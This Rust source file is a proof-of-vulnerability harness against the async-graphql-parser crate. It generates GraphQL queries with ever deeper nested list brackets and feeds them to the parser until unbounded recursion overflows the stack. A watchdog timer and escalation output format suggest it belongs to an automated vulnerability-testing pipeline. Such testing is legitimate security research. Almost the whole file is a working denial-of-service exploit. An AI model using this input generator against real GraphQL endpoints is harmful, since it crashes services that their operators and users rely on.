// PoV: async-graphql-parser / value — nested list value `{ f(x: [[[[ 1 ]]]]) }`; parse_value recurses, no limit
// Amplifier: nested list value `{ f(x: [[[[ 1 ]]]]) }`; parse_value recurses, no limit
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-value        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut s = String::with_capacity(2 * n + 24);
    s.push_str("{ f(x: ");
    for _ in 0..n {
        s.push('[');
    }
    s.push('1');
    for _ in 0..n {
        s.push(']');
    }
    s.push_str(") }");
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let text = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    match async_graphql_parser::parse_query(text) {
        Ok(_doc) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
